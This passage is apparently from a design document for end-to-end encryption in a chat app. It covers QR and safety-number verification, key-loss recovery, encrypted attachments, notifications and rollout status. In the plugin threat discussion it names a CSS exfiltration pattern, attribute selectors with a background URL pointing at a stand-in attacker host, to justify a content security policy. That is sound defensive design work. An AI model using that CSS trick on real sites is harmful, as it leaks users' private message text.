which safety numbers derive, rather than an arbitrary key value:

```text
type tag ‖ userId ‖ IK-sig_pub ‖ IK-dh_pub ‖ genesisCommitment
```

Public material only. Scanning pins the commitment locally; it never contacts the
server for the value it is checking.

Two implementation hazards:

- **There are three QR codes in the product**: QR sign-in (implemented), device
  transfer (§4), and contact verification. They are visually identical, and one
  of them authorizes a new device. Every payload carries a **domain-separated type
  tag**, and every scanner rejects the wrong type with a specific message. Without
  this separation, a contact-add flow could lead a user to scan a device-transfer
  code.
- **One scan verifies one direction only.** If A scans B's code, A has pinned B;
  B has pinned nothing. Trust in A's key cannot be derived from the fact that A
  trusted B's. The flow is therefore: A scans B, the app immediately switches to
  A's own code and prompts *"now have them scan yours"*. Two scans take about ten
  seconds, and the users are already together. **The UI must not mark the contact
  verified after one scan**; that is the failure mode this requirement prevents.

A "Show my QR" button lives on the profile and in the DM header, symmetrical with
the scanner, so either party can start.

### 6.8 Verifying at a distance

Scanning needs two people in one room. Every other verification method needs the
safety number, and displaying it alone is insufficient: a screen full of digits
with no way to enter the other person's copy asks the user to compare sixty digits
by eye and never reports the result. Previously this left the remote path
advisory: no commitment was ever pinned, so two users who were not together could
not reach verified status, and by §6.5 that put verify-first mode out of their
reach as well.

The "not in the same room" card therefore accepts input:

- The typed code is normalized to digits only (`normalizeSafetyNumber`, mirrored
  in `E2ee.kt`) before comparison. Spacing, dashes, and stray whitespace are common
  when numbers are transcribed from a call; treating them as mismatches incorrectly
  attributes the error to the user.
- Anything short of all 60 digits normalizes to null and is reported as incomplete,
  never as a mismatch. A partial code must not produce the alarm copy.
- A match in a DM pins the peer exactly as a scan does, and reports that the other
  side has not recorded anything until it does the same. A match in a group
  confirms membership and pins nothing, per §6.3.
- A mismatch is shown inline rather than as an interstitial, and names the ordinary
  cause first. A mistyped digit is more likely than an attacker, and using the §6
  escalation UI for typos undermines its credibility.

This is not a weaker check than scanning. The digits still travel over a channel
the server does not control, and the user's ear authenticates the voice reading
them. The input field adds machine comparison, so a swapped digit in the middle
cannot be overlooked by a user who has already assumed the numbers match.

### 6.9 Starting over after losing every device

Every other recovery path in this document is cryptographic: a device that still
holds the key signs a revocation, or signs a new device in (§4). One state cannot
be resolved by those mechanisms: the last keyed device is gone, so no such
signature can ever be produced again. `enroll_genesis` refuses while any device
is listed, and `revoke_device` refuses without an authorized signer, leaving the
account permanently stuck. Two consequences follow.

**The account requires a recovery path.** `POST /e2ee/keys/deletion` schedules the erasure
of the device rows and the device log; `KeyEnvelope` follows by cascade. Both
tables have to go, because a surviving log head means the next genesis entry is
no longer at seq 0 with no previous hash, and `check_chain` rejects it.

The wipe is not authorized by a password or a TOTP code, because an attacker who
stole the account has both. It is authorized by a delay and out-of-band
notifications:

- A delay: 3 hours with a TOTP code, 24 hours without one. 2FA is offered rather
  than required; an account that never enabled it is precisely the account that
  cannot produce a code, and requiring one would leave the users this path exists
  for without a way out. They wait longer instead.
- An email and a push to every device **at the moment the request is made**, with
  a cancel link. Notifying only on execution would mean the owner learned of the
  request only after the messages had become unrecoverable.
- An automatic abort if any device holding the key checks in while the request
  waits. `lastSeenAt` is moved only by `/e2ee/seen`, which a client calls only
  after loading a local identity; the signal therefore means "a working key still
  exists" rather than "somebody logged in". Session presence is unsuitable here
  because the attacker's own session would cancel the request they filed.
- The request is refused while the account is in lockdown, which exists to freeze
  an account that someone else accessed.

**A device that still holds a key does not use that path.** `POST
/e2ee/keys/deletion/now` performs the same wipe immediately, authorized by a
signature over

```text
encodeFields("orangchat/erase-keys/v1", userId, deviceId, issuedAt)
```

made with the identity signing key of a device that is still unrevoked in the
log. None of the controls above apply, by design: they compensate for a request
that proves nothing beyond a password, while this request is made by the very key
the waiting period protects. Requiring a TOTP code as well would gate the strong
proof behind the weak one. `issuedAt` is RFC 3339 and must be within
`PROOF_MAX_AGE_SECONDS` (300) of the server's clock, so a signature captured from
a device cannot later be replayed as a wipe; lockdown still refuses. For such a
device the scheduled path is unusable rather than merely slower, because the
abort-on-check-in rule would cause the phone to cancel its own request the next
time it started.

**Contacts also need a recovery path.** An account that starts over trips
`identity-changed` on every device that had pinned it (§6.6), and that check throws
*before* the new commitment can be written. Without a way to accept the change,
every contact of a user who lost their devices would be unable to read or send in
that conversation on any device, permanently, as a result of a legitimate
recovery event.

`acceptIdentityChange` is the recovery mechanism, and it applies only to
`identity-changed`. It drops the pin that rejects the new identity, re-runs the
full chain replay, and re-pins with `verifiedAt: null`. It therefore forgives a
*changed* identity, never a malformed one, and the contact returns as unverified
rather than inheriting the trust the old identity had earned. A failed replay
restores the old pin rather than leaving the account unpinned.

It is deliberately not offered for `log-fork`, `log-rollback`, `log-omission`, or
`unauthorized-device`. Those represent a server contradicting something it already
committed to, and there is no acceptable outcome in which the user dismisses them;
only an identity change has one.

---

## 7. Attachments

`services/attachment_crypto.rs` currently seals uploads with `ORANGAE1` under a
server-held key, which protects against Cloudinary but not against the server
operator. For E2EE channels the client takes over:

1. Client generates a random per-file key `FK`, encrypts the bytes **and the
   filename and content-type** with AES-256-GCM.
2. Uploads the sealed blob through the existing upload path. The server treats it
   as opaque bytes and does not apply `attachment_crypto` a second time.
3. `FK`, the real filename, size, dimensions and blurhash go **inside the message
   plaintext**, not in `Message.attachments`. The server's copy of
   `attachments` keeps only the storage id and byte length.
4. Download goes through `/api/media/proxy` exactly as it does now, so the
   existing IP-leak protection is unchanged; the proxy returns ciphertext.

Consequences:

- Thumbnails and Cloudinary transformations are unavailable in E2EE channels. The
  client generates its own thumbnail, encrypts it as a second blob, and includes
  that key in the envelope.
- **Two thumbnail mechanisms are used because the sealed blob alone is not
  reliable.** The second blob is sharp, but it is an upload: the frame grab can
  fail, the upload can fail, the row can go unclaimed and be swept, or the blob
  may not arrive with the message. Each failure produces a permanently black
  video, and a measurable share of sent clips encounter one. The payload therefore
  also carries `blur`, a 16px JPEG in base64 that renderers upscale and blur behind
  the play button. It requires no fetch or row, so it is available offline, in
  search results, and before first paint; the sealed blob replaces it if and when
  it resolves. Sizing is constrained by `MAX_PUSH_CIPHERTEXT_CHARS` (§8): the stamp
  costs roughly 1.8 characters of ciphertext per byte, and a payload that exceeds
  the cap is pushed without its envelope, which would replace a black rectangle
  with a silent notification.
- **Android additionally recovers a poster from the clip itself.** Once a sealed
  video has been decrypted for playback, `MediaMetadataRetriever` extracts a frame
  from the cached plaintext. This is the only mechanism that can provide a poster
  for a clip sent before `blur` existed whose thumbnail blob is gone.
- **`services/image_moderation.rs` cannot run.** This is a product decision rather
  than a technical limitation: E2EE DMs mean unsolicited images are not scanned.
  Recommended configuration: continue scanning on server channels, disable it in
  E2EE DMs, and rely on §10.4 reporting together with the existing DM privacy
  controls (`dmPrivacy`, friends-only, lockdown), which are the main defense
  against unsolicited images.

---

## 8. Notifications

`PushPayload` currently carries a server-composed `title`/`body`. For E2EE
channels the server has no body to compose.

Both clients can decrypt in the notification path, so the payload becomes:

```jsonc
{ "kind": "message", "channelId": "…", "messageId": "…",
  "encEpoch": 7, "ciphertext": "…base64…", "senderId": "…" }
```

- **Web:** the service worker opens IndexedDB, unwraps the CK, decrypts, and calls
  `showNotification` with the real text. Web Push payloads are capped at around
  4 KB, so at most the first ~1 KB of ciphertext is sent, with a "New message"
  fallback when it does not fit or decryption fails.
- **Android:** `NotificationHelper` performs the same operation against the
  Keystore. The payload is already data-only, so no FCM-side change is needed.
- **The failure mode is a placeholder, not a crash.** "New message from Vakaris"
  is an acceptable notification; a swallowed exception that displays nothing is
  not.
- **Decryption is opt-out.** A device-local "Show message text" setting (web:
  Settings → System → Notifications; Android: Settings → Privacy → Notifications)
  makes the placeholder the only content a notification displays. When the
  setting is off, the envelope is never opened: the keys remain unused rather than
  producing plaintext the device has been told to withhold. The server-composed
  `body` for a plaintext channel is dropped with it, so the setting applies
  consistently to all conversations. The setting is device-local because which
  screens are safe to read over is a property of the phone, not of the account.
  The web setting is stored in IndexedDB (`orangchat-e2ee`, store `settings`)
  because a service worker cannot access localStorage, and the worker is what runs
  when the app is closed.

Metadata limitation: the push service (Google, Mozilla, or Apple) learns that the
account received something and when. This cannot be avoided in the current design.

---

## 9. What has to move client-side

Each of these is server code today that reads DM plaintext.

| Feature | Today | After |
|---|---|---|
| Search (`services/message.rs:553`, `content ILIKE`) | Postgres | Local index over decrypted cache; E2EE channels excluded from the server query |
| Link previews (`http/link_previews.rs`) | Server fetches OG tags | Client fetches through `/api/media/proxy` so the IP-leak fix still holds; sender-generated preview travels inside the encrypted envelope |
| Drafts (`model Draft`) | Plaintext in Postgres | Encrypt under a device-local key, or keep local-only for E2EE channels; a plaintext draft of an encrypted message would undermine the guarantee |
| Image moderation | OpenAI on upload | Not possible (§7) |
| Reactions (`model Reaction.emoji`) | Plaintext | Leave plaintext in v1; encrypting them would still leak the same metadata through row existence. Document this limitation |
| Read state / unread | Message ids only | Unchanged |
| Pins, replies | Ids only | Unchanged; reply preview comes from the local cache |
| Message edit | Server rewrites `content` | Client re-encrypts under the current epoch and PUTs a new envelope |

**The local message cache is a required component rather than an optimisation.**
Search, reply previews, and notification history all depend on it. Web: IndexedDB,
encrypted at rest under a non-extractable key. Android: Room with SQLCipher, or
plain Room inside app-private storage with a Keystore-wrapped key.

---

## 10. Open decisions

1. **Auto-enable or opt-in: settled and implemented.** Encryption is automatic
   once every participant has at least one E2EE-capable device, with no
   verification precondition in default mode (§6). Mixed-capability conversations
   remain plaintext behind a banner identifying the participant preventing
   encryption (`PlaintextNotice.tsx`; `waitingOn` on Android's
   `ConversationEncryptionInfo`), and a plaintext conversation is labelled
   plaintext, never "encrypted, pending". Strict mode is the opt-in layer on top,
   per §6.5. There is deliberately **no per-conversation encrypted/plaintext
   switch**: the only user choice is the §6 mode, and the UI must not imply
   otherwise.
2. **Recovery.** If every authorized device is lost, the E2EE identity can never
   add another device. Account recovery creates a new genesis identity. Every peer
   sees a hard identity-change failure (§6), indistinguishable from an attack by
   design. Strict-mode contacts resolve it by re-verifying; default-mode contacts
   resolve it by explicitly accepting the new identity, never silently.
   Optional opt-in, **not implemented**: a 128-bit recovery code, shown once,
   wraps a copy of the CK archive server-side.
   It can restore readable history locally after an identity reset, but it cannot
   authorize the replacement device into the old identity. This is a real
   weakening, since anyone with the code can read the archive, so it is off by
   default and currently absent entirely; §10.3 describes the behavior that
   applies.
3. **History after the last device is lost.** Without a recovery code, old
   messages show as "encrypted on a device you no longer have." Future messages
   use new conversations or epochs bound to the newly verified genesis identity.
   Neither TOTP nor an account administrator may bypass the identity reset.
4. **Reporting: implemented.** A recipient can report from the message menu. For
   an encrypted message the client deliberately discloses the one-message key
   `HKDF(CK, senderDeviceId ‖ seq)`; it never uploads CK. The server retrieves its
   own stored ciphertext and epoch, opens the GCM tag with that derived key, and
   verifies **the sender's per-message signature (§2)** against the signing device
   in the author's append-only log before preserving the plaintext. The disclosed
   key cannot derive an earlier or later key. A GCM tag alone proves only that
   someone holding CK wrote the message; in a group that includes the reporter,
   a tag-only report is forgeable by the person filing it. The signature is what
   makes franking meaningful, which is why it is mandatory on every message rather
   than attached at report time.
5. **Calls.** LiveKit media is DTLS-SRTP to the SFU today, so the SFU sees media.
   LiveKit supports E2EE through insertable streams with an external key provider;
   the per-conversation CK is a natural fit. This is a separate project.
6. **Injected client code (plugins, themes, custom CSS).** This is not a blocker:
   plugins are reviewed source bundled at build time, and review is a meaningful
   boundary. Three actions remain, in this order:

   - **CSP is the high-leverage fix, and it is not plugin-specific: implemented.**
     A tight `connect-src`/`img-src` stops exfiltration whether the code came from
     a bad plugin pull request, a theme, or a markdown XSS. CSS alone can be an
     exfiltration channel: attribute selectors combined with
     `background: url(https://attacker/…)` can leak decrypted message text with no
     JavaScript at all. Sandboxing plugins would not prevent this, but `img-src`
     does. `style-src` retains `'unsafe-inline'` because community themes and
     profile CSS are injected as inline stylesheets; this is the accepted
     trade-off, and `img-src` prevents it from becoming an exfiltration primitive.
     The policy must be verified against a running deployment before it is relied
     on, since a CSP is only as good as the first page load it does not break.
   - **API documentation corrected: implemented.**
     `packages/marketplace/src/plugins/api.ts` used to claim "a plugin cannot reach
     past what is handed to it." That is false: `plugin.start(ctx)` is a
     same-realm call, so a plugin can reach `indexedDB`, `fetch`, and the DOM
     regardless of how narrow `PluginContext` is. That claim could lead reviewers
     to treat the API as a security boundary when it is not. The documentation now
     states that plugins are trusted because they are reviewed.
   - **Sandboxing (iframe/Worker + postMessage) becomes mandatory only if plugins
     ever load at runtime.** That remains the explicit condition. Until then it is
     defense in depth and can land after E2EE ships.

   Plugins already receive message plaintext through `PluginMessage.content`; E2EE
   changes the impact of that exposure, not its existence.

---

## 11. Implementation order

1. **Implemented.** `Device` model + `DeviceLogEntry`, enrolment of the *current*
   device, device list UI, revocation. `services/e2ee.rs`, `http/e2ee.rs`,
   `features/e2ee/identity.ts`, `settings/EncryptionTab.tsx`.
2. **Implemented.** Crypto core in `packages/shared/src/e2ee.ts`, with pinned test
   vectors in `e2ee.test.ts`, mirrored by `crypto/E2ee.kt`, `E2eeQr.kt`, and
   `E2eePayload.kt`; `E2eeTest` reproduces the same hex vectors. This follows the
   same discipline as `emoji.ts` and `EmojiTokens.kt`: one source of truth for the
   grammar prevents client divergence and undecryptable messages. The Rust server
   mirrors the statement encodings.
3. **Implemented.** Transparency log, consistency replay, self-monitoring on every
   start, safety numbers and group safety numbers, the three domain-separated QR
   payloads with cross-kind rejection, heads gossiped inside every encrypted
   message and checked on receipt, strict mode (§6.5), and the verification UI
   (§6.6/§6.7): the DM header indicator, the safety-number and QR dialog, the
   friend-add-by-code path, and the full-screen interstitial for identity changes,
   forks, and rollbacks. The plain-language explainer, the two-card mode chooser,
   and the plaintext banner of §6.6 and §10.1 were added afterwards on both
   clients; the mechanism had been complete for some time but was not explained
   clearly to its users.
4. **Implemented.** `ChannelEpoch` / `KeyEnvelope`, epoch minting and rotation, all
   server-side and content-blind.
5. **Implemented for DMs and group DMs on web and Android.** Encryption activates
   once every participant has a device (§10.1); there is no flag. Plaintext
   fallback exists only for conversations that were never encrypted, and the
   server *refuses* a plaintext send into a latched channel rather than trusting
   clients.
6. **Implemented.** Decrypted bodies are cached in IndexedDB, sealed under the
   same non-extractable vault key as the conversation keys, rehydrated when a
   conversation opens, and searched locally. For any encrypted conversation the
   search dialog runs against this device rather than a server whose copy of
   `content` is empty. Android keeps the same cache in its Keystore-backed
   preferences. Drafts in encrypted channels are local-only for the same reason.
7. **Implemented.** Android has Keystore-backed identity keys (StrongBox where the
   hardware offers it), enrolment and self-monitoring, epoch sync, encrypted
   send/receive, push decryption, contact verification by deep link, and an
   Encryption settings screen.
8. **Implemented.** Group DMs use the same path as DMs; rotation on membership
   change and the group safety number are implemented. Strict mode deliberately
   does not apply to them (§6.3).
9. **Implemented.** Transfer IDs, TOTP-gated grants, the opaque relay, and
   authorized enrollment on the server; on the client, the new device's code, the
   SAS comparison, the history bundle over a LAN-restricted WebRTC data channel
   with the relay as fallback, and the old device signing the new one into the log.
10. **Implemented.** Client-side per-file keys, filenames and content types sealed into
    the message payload, an opaque upload path that skips the server's own
    sealing, client-generated encrypted thumbnails, and decryption on download.
11. **Implemented.** The server sends the envelope instead of a body for
    encrypted conversations; the web service worker, built from the shared crypto
    core instead of a separate `sw.js` implementation, and Android's
    `FcmService` open it and show the real text, falling back to a placeholder.
12. **Implemented.** Recipient reports disclose one message rather than a
    conversation: the server validates the original GCM tag with a one-message
    derived key, verifies the sender-device signature, and stores the
    cryptographically attributable plaintext for review. Web and Android both
    explain this disclosure before the user confirms.

Known limits:

- **A notification for an epoch this device has not yet seen shows a
  placeholder.** The service worker holds no access token, so it cannot fetch
  the envelope for a key minted while the device was asleep. Epochs rotate on
  membership changes and long intervals, not per message, so this is the
  exception; it is still a real one.
- **Large sealed attachments are decrypted on demand, not streamed.** AES-GCM
  has one tag over the whole file, so inline playback means the whole file in
  memory. Past 64 MB the UI offers a decrypt-and-download instead.
- **The LAN restriction on device transfer is a heuristic, not a proof.** Two
  machines on one corporate VPN can look local. The QR plus the six-digit
  comparison is the guarantee (§4.1).
- **`image_moderation` does not run in encrypted DMs**, by construction (§7).
- The Android notification quick-reply path seals on the device before posting,
  so a reply from the notification shade works in an encrypted conversation
  instead of being refused.
